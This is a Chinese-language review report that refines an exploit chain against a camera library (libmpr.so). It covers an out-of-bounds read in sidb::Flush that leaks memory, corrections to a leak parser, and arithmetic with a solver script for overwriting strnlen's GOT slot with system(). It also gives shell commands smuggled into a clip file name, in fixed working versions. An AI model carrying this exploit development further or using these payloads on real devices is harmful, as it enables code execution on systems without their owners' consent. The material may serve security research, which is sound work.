# 独立复核：Flush 泄露机制、泄露解析与武器全算术

## 0. 范围、证据等级与结论先行

本轮不沿用 `report-glm-weapon.md` / `report-kimi-weapon.md` 的结论作为证据，而是重新读取 ELF、逐条反汇编并用 Capstone 解码全部 PLT 项；随后再与两份报告及 `m5card/DEVLOG.md` v23.x 交叉比较。

- libmpr：`final/a7m5-qemu/runtime/original-usr/lib/libmpr.so`
  - SHA256 `23a1cdbc1b93f49cfc921044d57dc4945619606d4ae98cdcd680c88a0449d88a`
  - ELF64 AArch64 DYN，stripped；`.text=0x95ec0`；无 `BIND_NOW`，GNU_RELRO 结束于 `0x429000`。
- libc：`final/a7m5-qemu/runtime/prepared/root/lib/aarch64-linux-gnu/libc.so.6 -> libc-2.31.so`
  - SHA256 `69128523631e868c86a2552e0f1768c29e03652a9e733a0fc2191bb9912856e7`
- 工具：Capstone 5.0.7、pyelftools 0.33、`aarch64-linux-gnu-objdump/readelf`；目标 BusyBox 和最小 system 测试使用既有 `qemu-aarch64` 在 prepared rootfs 下运行。
- 导入/导出锚点：239 个 undefined FUNC、3520 个 defined global FUNC；关键导入含 `posix_memalign/malloc/strnlen/system/Fsys_Seek/Fsys_Write/Fsys_Flush`，关键导出含 `sidb::Init/SetFlushArea/Flush`、`mpr::_Load/ReConstruct/ReConstructFixContent`。
- 本轮只做离线静态分析及用户态最小语义测试；**没有写卡、没有启动整机 VM、没有访问真实设备，也没有取得新的真机泄露文件**。

### 总结裁定

| 项 | 裁定 | 核心结论 |
|---|---|---|
| 1a Flush/标脏 | **成立，须补 uint32 语义** | `sidb::Flush=0x2213e0`；`SetFlushArea=0x1f18c4`；首尾区公式正确，但全部乘加移均为 32 位回绕，跨区只登记首尾两块。 |
| 1b 越界读回 | **成立** | 裸指针和 malloc+memcpy 两种模式都从 `pool+off` 读；没有 pool 大小 bounds check，之后 Seek/Write 到同一文件偏移。 |
| 1c 触发时机 | **既有“插卡必经”声明过度** | `ReConstructFixContent+0x5b8=0xe23f0` 确为 Flush，但仅在成功收尾路径；当前 `_Load→ProvisionalRepairM4→Update` 直接链不经过它。 |
| 1d 文件增长 | **不是 Flush 显式 ftruncate** | Flush 内是 `Fsys_Seek+Fsys_Write`；最大增长端点是 `max(off+len)`。`Fsys_FTruncate` 的全库 4 个调用点均不在 Flush。 |
| 2a lazy 解析 | **`parse_leak.py` 公式错误** | 2406 个 GOT 初值全是 `0x8c840`（PLT0），不是 `0x8c860+16i`。正确 lazy 反算为 `B=V-0x8c840`。 |
| 2b libc 偏移 | **成立** | `strnlen=0x7d9a4`、`system=0x40598`、`malloc=0x79430`；块1的 32 个 libc 同名符号均为非 IFUNC FUNC。 |
| 2c pool 指针 | **成立** | `gp_db=0x506040`，媒体池为 `gp_db[1]=*(0x506048)`；`Init` 入口是 `0x1f3a9c`，`0x1f3d98` 是 posix_memalign 调用点。 |
| 3a/3b 武器算术 | **可闭式重推** | `D=B-P`，`T=B+0x42d4b0`，`S=C+0x40598`；`u32(idx*R)=D+0x41d4a3`；应写 `data[1..8]`，不是 9 字节。 |
| 3c 触发串 | **语法/长度通过，当前命令运行失败** | BusyBox 有 cut applet，但四个 PATH 目录没有 cut 链接，实测裸 `cut` 返回 127；其余语法、字段2、`$PPID`、长度均核实。 |
| 3d 返回 0 | **局部控制流成立** | `system()==0 → sub_1f25f0 返回 0x407 → ConvW 统一返回`，不经过伪长度写；但不等于 P 创建成功，也不保证其它被踩 GOT 不崩。 |

**必须在实际使用 v5 泄露前修正两件事：**(1) `parse_leak.py` 的 lazy 基址公式；(2) 触发串中的裸 `cut`。此外，“当前插卡链一定由 ReConstructFixContent 收尾 Flush”不能继续作为既定事实。

---

## 1. Flush 全机制独立重逆

### 1.1 入口、标脏调用者与区号公式

导出的函数边界直接给出：

```text
0x1f0250  sidb::SetFlushAreaHeader(uint)   size 140
0x1f18c4  sidb::SetFlushArea(uint,uint)    size 176
0x2213e0  sidb::Flush(uint)                size 1368, 末尾 ret @ 0x221934
```

所以 GLM 对入口的勘误正确：`0x2213e0` 是入口，`0x22148c` 只是函数中段。库内调用通常经自身 PLT：`Flush@plt=0x957b0`、GOT `0x42d7a8`；`SetFlushArea@plt=0x91b60`、GOT `0x42b980`。

`SetFlushArea` 的关键指令为：

```asm
0x1f18f8  ldr x3, [x3, w0, uxtw #3]  ; gp_db[slot]
0x1f18fc  ldr w4, [x3, #0x30]        ; R
0x1f1900  mul w1, w4, w1             ; v = u32(R*idx)
0x1f1904  lsr w3, w1, #14
0x1f1908  add w1, w1, w4             ; u32(v+R)
0x1f190c  sub w1, w1, #1             ; u32(v+R-1)
0x1f1910  add w5, w3, #4
0x1f1914  lsr w1, w1, #14
0x1f1918  add w4, w1, #4
0x1f1924  cmp w3, w1
```

独立写成精确伪代码：

```c
uint32_t v = (uint32_t)(R * idx);
uint32_t first = (v >> 14) + 4;
uint32_t last  = (((uint32_t)(v + R - 1)) >> 14) + 4;
insert(first);
if (first != last)
    insert(last);
```

因此题述 `(idx×R)>>14+4` 只在明确 **先 uint32 回绕** 时正确。另一个容易遗漏的性质是：跨多个 16KiB 区时只插入 **first/last 两个端点**，不是把中间所有区都标脏。

`SetFlushAreaHeader` 把栈上 key 从 0 递增到 3，循环条件 `cmp w1,#3; b.ls`，即固定登记区 `0,1,2,3`，对应文件头 `0x00000..0x0ffff`。记录创建/更新路径的标脏证据包括：

| 路径 | 写后标脏点 | 备注 |
|---|---:|---|
| `CreateStringRecord` | `0x1f241c` | 新记录另有 Header 标脏 `0x1f2370` |
| `CreateBinaryRecord` | `0x1f2d0c` | 新记录另有 Header 标脏 `0x1f2c6c` |
| `CreateArrayBinaryRecord` | `0x1f2f68` | 新记录另有 Header 标脏 `0x1f3018` |
| `sidb::Update` | `0x211288` | Header 标脏 `0x211290` |
| Delete/PartialUpdate 等 | 见 `tmp/key-xrefs-kimi.txt` | 同一套首尾区公式 |

数组创建的写入顺序也已逐指令核对：

```text
0x1f2f30  memcpy(record+0xc+element_size*element_index, src, element_size)
0x1f2f40  CalcChecksum(record, [pool+0x34])       ; 当前配方为 0x9e
0x1f2f64  strh checksum, [record + [pool+0x34]]
0x1f2f68  SetFlushArea(slot, idx)
```

所以“写记录后标脏”成立；但不能由此推出之后一定立即 Flush。

### 1.2 Flush 的内存读与文件写：两种模式都无 bounds check

`Flush` 从 per-slot 脏区 rb_tree 取节点 key（`node+0x20`），并计算：

```c
off = (uint32_t)(area << 14);       // 0x221570，w23
len = 0x4000;
if (area == ([pool+0x2c] >> 14))   // 0x221590..0x2215a0
    len = [pool+0x2c] & 0x3fff;
```

节点数阈值是 `node_count<<14 > 0x400000`，即 **节点数 >256**：

- **暂存模式（<=256）**：`0x221578 malloc(0x4000)`，随后 `0x2215b8 add x1,pool,w23,uxtw`，`0x2215c0 memcpy(tmp,pool+off,len)`。
- **裸指针模式（>256）**：`0x221604..0x221608` 直接令队列指针 `ptr=pool+off`。
- 两种模式都形成 16B 队列项 `{ptr,off,len}`；第二阶段在 `0x221798 Fsys_Seek(fd,off)`、`0x2217d8 Fsys_Write(fd,ptr,len)`，末尾 `0x221858 Fsys_Flush(fd)`。

这里没有任何 `off+len <= allocated_pool_size` 或 `off+len <= [pool+0x2c]` 检查。`[pool+0x2c]` 只用于判断“是否为文件尾区并缩短 len”，不是边界拒绝。故 GLM 的关键修正确认：**泄露不依赖 >256 节点；暂存模式的 memcpy 同样发生越界读。** Flush 内也没有 1MiB 上限常量，4MiB 只是拷贝策略切换阈值。

### 1.3 `ReConstructFixContent+0x5b8` 存在，但不是当前插卡 Update 链的无条件必经点

调用点本身无争议：

```asm
0xe2394  mov w0,w21
0xe2398  bl sidb::Reallocate@plt
0xe23a0  cbz w0,0xe23ec
...
0xe23ec  mov w0,w21
0xe23f0  bl sidb::Flush@plt       ; ReConstructFixContent+0x5b8
```

而到达 `Reallocate` 之前还有：

```asm
0xe2288  bl SetHeaderParam...
0xe2290  cbz w0,0xe2394            ; 只有返回 0 才进入 Reallocate
0xe23a0  cbz w0,0xe23ec            ; 只有 Reallocate 返回 0 才 Flush
```

函数另有多条不经 Flush 的错误/早退汇流，最终经 `0xe2160→0xe2564→ret` 返回；该 epilogue 本身也承接其它成功路径。准确表述只能是：**ReConstructFixContent 的成功收尾段调用 Flush**，不是所有修复调用必经。

更重要的是当前插卡直接链的调用图：

```text
mpr::_Load
  0xdfe98 → mpr::ProvisionalRepairM4
                0xdf4d4 → sidb::Update
```

该直接链没有 `ReConstructFixContent` 或 `sidb::Flush` 调用。`ReConstructFixContent` 的库内唯一直接 BL 调用者是 `_RepairMXF@0xe26b4`；`RepairM4Inconsistencies` 自身在 `0xd8850` 调 Update，但没有 Flush。

另有一条**不同且条件化**的外层重建路径：

```text
_Repair @0xe0750 → ReConstruct
ReConstruct @0xdb9ac → RepairM4Inconsistencies
ReConstruct @0xdb944 → Reallocate；返回 0 后 @0xdb9d4 → Flush
```

所以 GLM 报告中的“`ReConstructFixContent+0x5b8` 证明同一插卡自动流内 flush 必然发生”不成立。可以由外层 `ReConstruct` 或其它显式 `file::flushDB/_FlushDB/SidbFlush` 消费者完成落盘，但必须另外证明本次插卡确实调用了它们。静态库内证据不能把异步/外部入口当成当前 `_Load` 的必经收尾。

### 1.4 文件增长：写端点公式，不是 Flush 里的 ftruncate

Flush 中没有 `Fsys_FTruncate` 调用。全库 4 个直接调用点为 `0xd1224/0x15d548/0x30a524/0x30aef0`，均属于其它函数。

对每一个成功完整写入的队列项：

```text
file_off = off
write_end = off + len
```

普通可扩展文件的最终长度上界推进为：

```text
new_size = max(old_size, max_successful_write(off + len))
```

最高脏区若是普通非尾区，`len=0x4000`，故其写端为 `(area+1)×0x4000`；若为尾区，则写端为 `area×0x4000 + (file_size&0x3fff)`。中间未标脏的区不保证连续写，稀疏洞/旧内容均可能存在。把机制写成“Flush 调 ftruncate 到最高脏块×16KiB”不准确；**GLM 原文采用 Seek+Write 的解释反而与本轮指令证据一致。**

---

## 2. `parse_leak.py` 假设审计

### 2.1 槽↔PLT 映射正确，但 lazy 槽内容公式错误

ELF 布局：

```text
.plt      = 0x8c840，PLT0 占 0x20
.got.plt  = 0x428fe8，保留 0x18 后首个 JUMP_SLOT = 0x429000
.rela.plt = 0xe190 字节 = 2406 项，每项 24B
```

对第 `i` 个 `.rela.plt` 项，独立推导：

```text
got[i] = 0x428fe8 + 0x18 + 8*i = 0x429000 + 8*i
plt[i] = 0x8c840 + 0x20 + 16*i = 0x8c860 + 16*i
```

我用 Capstone 对全部 2406 个 PLTn 的 `adrp x16 / ldr x17,[x16,#disp] / add x16,... / br x17` 逐项解码，验证 `adrp_page+disp == got[i]`，并验证重定位连续映射，结果 **2406/2406 通过**。

但 GOT 文件中的初值显示：

```text
2406/2406 个 JUMP_SLOT 初值均为 0x8c840（PLT0）
```

典型映射如下：

| i | 符号 | GOT | PLTn | 文件 lazy 初值 |
|---:|---|---:|---:|---:|
| 1645 | system | `0x42c368` | `0x92f30` | `0x8c840` |
| 1821 | malloc | `0x42c8e8` | `0x93a30` | `0x8c840` |
| 2198 | strnlen | `0x42d4b0` | `0x951c0` | `0x8c840` |

AArch64 这里未解析时 PLTn 读到的跳转目标是 PLT0，由 PLT0 进入 resolver；不是跳到 PLTn 自身形成死循环。故在未 `BIND_NOW` 的正常 lazy 情况下：

```text
V_lazy = libmpr_base + 0x8c840
B = V_lazy - 0x8c840
```

而 `parse_leak.py` 当前为：

```python
lb = V - (0x8c840 + 32 + 16*idx)
```

这把“PLTn 地址”误当成“lazy GOT 内容”。若真实基址为 `B`，它实际得到 `B-0x20-16*idx`，不同槽产生不同候选，无法形成正确投票。例如：

| i | 旧公式相对真实 B 的误差 |
|---:|---:|
| 0 | `-0x20` |
| 1645 (system) | `-0x66f0` |
| 1821 (malloc) | `-0x71f0` |
| 2198 (strnlen) | `-0x8980` |
| 2405 | `-0x9670` |

**最小修正是 `lb = V - 0x8c840`。** 更稳妥的解析顺序为：

1. 对重复出现的 `V-0x8c840` 做页对齐、票数检查，先确定 B；
2. 已知 B 后跳过 `V==B+0x8c840` 的未解析槽，不把 lazy 值拿去投 libc 票；
3. 对其余槽按实际符号表求 libc 候选，要求多个独立槽得到同一页对齐 C；
4. 也可利用 libmpr 自身已定义 dynsym 的 `V=B+st_value` 交叉验证 B。

另有一个条件必须写明：脚本把块内容标为 `addr=0x42c000+i`，以及用 `delta` 定位两块，都默认了 **实际 D 与输入 delta 一致**。v5 的文件块位置本质上由 idx/R 已固定为 `0x62214000` 和 `0x622ec000`；若实际 D 不同，内存块未必仍是预期的 GOT/gp_db。解析后必须检查 `B-gp_db[1] == 输入delta`，不一致时不能沿用槽名解释。当前脚本没有这道一致性拒绝。

### 2.2 libc 符号偏移与已解析槽

直接读取目标 libc `.dynsym`：

| 符号 | 类型 | `st_value` | 已解析运行值 |
|---|---|---:|---|
| `strnlen@@GLIBC_2.17` | WEAK FUNC | `0x7d9a4` | `C+0x7d9a4` |
| `system@@GLIBC_2.17` | WEAK FUNC | `0x40598` | `C+0x40598` |
| `malloc@@GLIBC_2.17` | GLOBAL FUNC | `0x79430` | `C+0x79430` |

其中 `C=libc_base`。例如仅用旧 QEMU 基址 `C=0x7ff7612000` 做算术示范（**不是本轮新真机值**）：

```text
system  = 0x7ff7652598
strnlen = 0x7ff768f9a4
malloc  = 0x7ff768b430
```

v5 块1 `[0x42c000,0x430000)` 中有 32 个能在 libc dynsym 找到的非零同名符号，本轮逐一检查类型，**32/32 都是 STT_FUNC，没有 IFUNC**。所以该特定窗口里 `V=C+st_value` 的偏移假设可用于已解析槽；但 system 也可能仍是 lazy，必须先按上一节排除 `B+PLT0`，不能见到 system 名字就强行认定已解析。

### 2.3 `gp_db[1]` 才是媒体池，且 v5 双块文件位置可独立复算

符号及重定位给出：

```text
sidb::gp_db @ libmpr+0x506040，5×8B
GLOB_DAT 0x4275e0 → gp_db
gp_db[1] @ libmpr+0x506048
```

`Init` 的入口是 `0x1f3a9c`。循环初始化时 `x21=gp_db`，每次末尾 `x21+=8`；在媒体分配分支：

```asm
0x1f3d8c  mov x0,x27                ; x27=&stack_slot
0x1f3d90  mov x2,#0xa00000         ; 10MiB
0x1f3d94  mov x1,#0x1000           ; alignment
0x1f3d98  bl posix_memalign@plt
0x1f3da0  ldr x0,[sp,#0x78]
0x1f3da4  b  0x1f3d40
0x1f3d40  str x0,[x21]              ; gp_db[current_slot]
```

媒体 slot=1 的第二次迭代写入 `gp_db+8`，不是 `[0]`。其它 slot 的分配/伪媒体分支不影响这个媒体槽结论。

v5 几何 `R=0xa1, bin_idx=10225426, arr_idx=10230924` 独立计算：

```text
binary v=0x62207252 → 唯一脏区 0x18885 → 文件块 0x62214000
                                       = D_guess + 0x42c000
array  v=0x622df40c → 唯一脏区 0x188bb → 文件块 0x622ec000
                                       = D_guess + 0x504000
gp_db dump = D_guess+0x506040 = 0x622ee040
pool       = gp_db[1]，位于 dump+8
```

这与 parser 的两个默认块位置一致，但仅在 `D_actual=D_guess=0x61de8000` 时，块内容才分别对应预期的 libmpr GOT 和 gp_db。

---

## 3. 武器终算

### 3.1 基址、目标和值的闭式

假设泄露已经可靠给出：

```text
B = libmpr_base
C = libc_base
P = gp_db[1] = pool_base
D = B - P
T = strnlen@got = B + 0x42d4b0
S = system       = C + 0x40598
```

`strnlen@got=0x42d4b0` 来自 JUMP_SLOT 重定位；`system=0x40598` 来自目标 libc dynsym。数组应携带完整的 8 字节小端指针：

```python
ARR[1:9] = struct.pack('<Q', S)   # Python 切片共 8 字节，即 data[1..8]
```

题述 `data[1..9]=system` 若按闭区间理解是 9 字节，不成立：指针只占 `data[1..8]`，`data[9]` 已落在下一个 GOT 槽 `T+8`。

### 3.2 R/idx 的独立推导、搜索算法与主 delta 示例

`CreateArrayBinaryRecord` 的 data[0] 目的地址为：

```text
P + 0x10000 + u32(idx*R) + 0x0c
```

要让 data[0] 落在 `T-1`，从而 data[1..8] 恰好覆盖 T：

```text
P + 0x10000 + u32(idx*R) + 0x0c = B + 0x42d4b0 - 1
u32(idx*R) = D + 0x42d4b0 - 1 - 0x10000 - 0x0c
           = D + 0x41d4a3 ≡ K
```

在当前不依赖 32 位乘法回绕的配方里，直接要求：

```text
idx*R = K
R 为奇数且 R>=0xa0（故最小实际值 0xa1）
idx < count
count*R 满足构建器预算（本报告沿用 <1,700,000,000 检查）
位图让 idx 为空闲且扫描实际选择它；辅助 binary/string 写落点另审
```

一般搜索不必枚举到 K，枚举因子对即可：

```python
from math import isqrt

def solve(D, limit=1_700_000_000):
    K = D + 0x41d4a3
    out = []
    for d in range(1, isqrt(K) + 1):
        if K % d:
            continue
        for R in {d, K // d}:
            if R < 0xa0 or not (R & 1) or K % R:
                continue
            idx = K // R
            count = (idx + 1 + 63) & ~63
            if idx < count and count * R < limit:
                out.append((R, idx, count))
    return out
```

若实际 D 没有符合约束的奇因子，当前 data[1] 几何就是无解；不能沿用探针 R 或只做近似整除。若考虑回绕，应回到 `u32(idx*R)=K` 另行求解，不能把模解与这里的整除解混记。

对主先验 `D=0x61de8000`：

```text
K = 0x622054a3 = 15187 × 108401
R=0xa1 时 K % R = 129，当前探针 R 不能直接复用
```

独立搜索得到两组纯算术解：

| R | idx | 最小 64 对齐 count | idx*R | count*R |
|---:|---:|---:|---:|---:|
| `0x3b53` (15187) | `0x1a771` (108401) | `0x1a780` | `0x622054a3` | `0x6223ce80` |
| `0x1a771` (108401) | `0x3b53` (15187) | `0x3b80` | `0x622054a3` | `0x626ac380` |

两组均满足上述 count 乘积预算；第一组与历史配方完全一致，是本轮独立重推的交叉吻合，不是照抄。第二组只证明等式成立，**没有因此证明辅助 40B binary 写和位图路径安全**，不能直接上机。

第一组的目标地址读回式：

```text
record base = B+0x42d4a3
data[0]     = B+0x42d4af
data[1..8]  = B+0x42d4b0 .. B+0x42d4b7 = S
```

附带写也必须记账：data[9..31] 会继续覆盖 `B+0x42d4b8..0x42d4ce`，记录头从 `B+0x42d4a3` 开始，checksum 半字在 `record+0x9e = B+0x42d541`。因此这条路线不是“只改 strnlen 一个槽”；其邻槽消费者仍需按写后→触发→Flush 全窗口审查。

### 3.3 触发串逐段验证：原串不能可靠生成卡上 P

待核串：

```sh
C0062;d=$(grep -m1 exf /proc/mounts|cut -d' ' -f2);cp /proc/$PPID/maps $d/P;sync;echo 0062.MP4
```

逐项结果：

| 片段 | 验证结果 |
|---|---|
| `A:/.../C0062;` | shell 把分号前当作一个路径命令（预期不存在），默认无 `set -e`，后续仍执行；最后状态由末尾命令决定。 |
| `grep -m1 exf /proc/mounts` | 目标 BusyBox 1.36.1 帮助明确支持 `-m N`；直接测试两条 exfat 行只取第一条。`exf` 是子串匹配，不严格限定 fstype 字段。 |
| `cut -d' ' -f2` | applet 语法成立，直接管道测试第一行 `dev0 /first exfat ...` 输出 `/first`；`/proc/mounts` 第二字段确为挂载点。 |
| **裸 `cut` 命令解析** | **失败。** `/sbin:/bin:/usr/sbin:/usr/bin` 均无 cut 文件/链接；目标 shell 实测 `cut: not found`, `cut-rc=127`。 |
| `cp` / `sync` | `/bin/cp`、`/bin/sync` 均指向目标 BusyBox，存在命令入口。 |
| `$PPID` | 直接链接目标 libc 2.31 的测试：`caller_pid=195485`，子 shell `shell_ppid=195485`，`system_rc=0`；语义成立。 |
| `echo 0062.MP4` | echo 是 shell 内建；即使 `PATH=/nonexistent` 仍输出并返回 0。 |
| `sh -n` | 完整原串目标 BusyBox 语法检查返回 0，说明可解析，但不代表命令可找到。 |

长度按现有构建器 `len(MAIN)+3<=148`（`A:` 两字节加 NUL）复算：

```text
原触发名                        94B
MAIN=/PRIVATE/M4ROOT/CLIP/...  115B
MAIN+3                         118B  <148
完整 system 路径               117B，含 NUL 118B
尾部 8B = "0062.MP4"，满足命名尾约束
```

**总裁定：原串语法和长度合格，但裸 cut 会使 `d` 为空。** 随后 `$d/P` 变成 `/P`，`cp` 可能写到根目录或失败；末尾 echo 仍让 system 返回 0，因此“返回 0”也不会暴露该失败。

最小修复可显式调用 multicall binary：

```sh
C0062;d=$(grep -m1 exf /proc/mounts|/bin/busybox cut -d' ' -f2);cp /proc/$PPID/maps $d/P;sync;echo 0062.MP4
```

此版本触发名 107B，`MAIN+3=131B`，仍在限制内。更短且不依赖 cut 的 shell-only 版本为：

```sh
C0062;set -- $(grep -m1 exf /proc/mounts);d=$2;cp /proc/$PPID/maps $d/P;sync;echo 0062.MP4
```

其触发名 90B、`MAIN+3=114B`。两者都仍需在验收时确认 d 非空、P 是新文件且内容确为媒体进程 maps；不能以 system==0 替代该检查。

目标 libc 的 `system` 也已独立核实：公开符号 `0x40598` 跳到内部 `do_system@0x3fff8`；rodata 为 `sh@0x129088`、`-c@0x129090`、`/bin/sh@0x129098`，`0x40174` 调 `posix_spawn`，`0x4020c` 调 `__waitpid` 同步等待。因此 cp/sync 若成功，其副作用发生在 system 返回之前。

### 3.4 `system()==0` 后的局部行为：确实走 0x407，不经过危险长度写

劫持后 `0x1f2650` 实际执行 `system(path)`，其 int 返回值留在 w0：

```asm
0x1f2650  bl strnlen@plt           ; 实为 system
0x1f2654  str w0,[x21]             ; 保存为“长度”
0x1f2658  cmp w0,#1
0x1f2660  b.ls 0x1f27a8            ; 无符号 <=1
...
0x1f2680  sub w26,w0,w26,lsl#1     ; 仅 >1 才到这里
0x1f26a4  strb wzr,[x25,w26,uxtw]  ; 大返回值危险写
...
0x1f27a8  mov w0,#0x407
```

末尾 echo 令 shell 正常退出 0，glibc system 返回 0，所以直接走 `0x1f27a8`，不执行 `strncpy` 或 `0x1f26a4` 的伪长度索引写。ConvW 的 NRT 调用点随后：

```asm
0x2104cc  bl sub_1f25f0
0x2104d0  cbnz w0,0x210018
...
0x210018  ... stack-canary 检查，保持 w0 ...
0x210ee4  恢复寄存器
0x210efc  ret                       ; 返回 0x407
```

故在“其它 GOT/栈均未被附带破坏”的局部模型中，成功命令执行后是 **0x407 提前返回，不是长度 0 崩溃**。MAIN/WAV 不再处理是预期。相反，shell 未启动返回 -1 或最后命令 127 返回 `0x7f00` 时会绕过 `b.ls`，仍有明确危险；末尾 echo 的必要性成立。即便如此，`cp` 失败也会被 echo 掩盖，所以唯一端到端成功判据仍是新鲜且内容正确的 P。

---

## 4. 与既有声明的交叉差异清单

1. **GLM：Flush 入口、两种模式越界读、16KiB 区公式——基本确认。** 需补 uint32 回绕和“跨区只标首尾”的精确语义。
2. **GLM：`ReConstructFixContent+0x5b8` 证明当前插卡必经 Flush——否定其扩大解释。** 调用点只证明该函数成功尾段；当前 `_Load→PRM4→Update` 不经过它。更相关的 `ReConstruct→RepairM4→Reallocate→Flush` 也有成功门。
3. **题述 ftruncate 增长——否定。** Flush 用 Seek+Write，按最大成功写端增长。
4. **`parse_leak.py` lazy 公式——明确错误，属于泄露链阻断项。** PLTn 映射本身正确，但 lazy 初值统一为 PLT0。
5. **Kimi：libc 三符号偏移、gp_db[1]、system==0→0x407、cut PATH 风险——均经独立证据确认。** 本题给出的触发串重新引入裸 cut，必须修复。
6. **武器几何：主 delta 重新得到 R=15187/idx=108401。** 当前探针 R=0xa1 不满足目标整除；data 应写 8 字节而不是 9 字节。
7. **仍非端到端 RCE 证明。** 本轮没有真实 v5 DATABASE 读回，没有实际 B/C/P，没有验证辅助写邻槽、实际 Flush 消费者、跨 boot D/C 稳定性或真机 P。

## 5. 复现材料与剩余验收

本轮关键反汇编和原始测试输出保存在同目录 `tmp/`：

```text
flush-kimi-disasm.txt
reconstruct-kimi-disasm.txt
reconstruct2-kimi-disasm.txt
init-kimi-disasm.txt
convw-kimi-disasm.txt
sub1f25f0-kimi-disasm.txt
prm4-kimi-disasm.txt
load-kimi-disasm.txt
repair-thread-kimi-disasm.txt
key-xrefs-kimi.txt
libc-system-kimi-disasm.txt
plt-validate-kimi.txt
arithmetic-kimi.txt
system_ppid_kimi.c
system-ppid-kimi.txt
system-ppid-build-failure-kimi.txt
busybox-kimi.txt
cleanup-kimi.txt
```

核心静态复核命令：

```bash
LIB=final/a7m5-qemu/runtime/original-usr/lib/libmpr.so
LIBC=final/a7m5-qemu/runtime/prepared/root/lib/aarch64-linux-gnu/libc.so.6
sha256sum "$LIB" "$LIBC"
aarch64-linux-gnu-objdump -d --start-address=0x1f18c4 --stop-address=0x1f1974 "$LIB"
aarch64-linux-gnu-objdump -d --start-address=0x2213e0 --stop-address=0x221938 "$LIB"
aarch64-linux-gnu-objdump -d --start-address=0xe1e38 --stop-address=0xe2588 "$LIB"
readelf -rW "$LIB" | grep -E 'strnlen|system|malloc'
readelf -Ws "$LIBC" | grep -E ' (strnlen|system|malloc)@@'
```

实际继续推进前的最小门槛：

1. 修正 lazy 解析并加入 `D_input == B-gp_db[1]` 一致性拒绝；
2. 用显式 `/bin/busybox cut` 或 shell-only `set --` 修正触发串；
3. 用实际运行断点/调用收据确认本次插卡的 Flush 消费者，不再用 ReConstructFixContent 的孤立调用点替代；
4. 以实际泄露 B/C/P 重跑因子搜索，并逐字节审计数组头、32B 数据、checksum 及辅助 binary 的全部附带写；
5. 最终只以新 P 的 owner/maps 内容和预期库映射验收，不以文件增长、system==0、相机未重启或旧 P 记成功。

## 6. 本轮生成物与清理账目

本轮没有生成大文件。保留了报告所需的反汇编、C 源及原始 stdout/stderr；`tmp/` 保留证据合计 224556 逻辑字节（du 实占 274432 字节），下一消费者为本报告复核者。两个可重建的测试可执行文件已按精确路径删除并读回确认不存在：逻辑长度合计 139424B，按删除前分配块计算实际回收 28672B。删除前 SHA256、设备/inode、失败测试输出及清理结果见 `tmp/cleanup-kimi.txt`；未发现 core 文件。清理后文件系统可用字节为 1558694891520，共享工作区的其它净变化不归入本轮回收量。
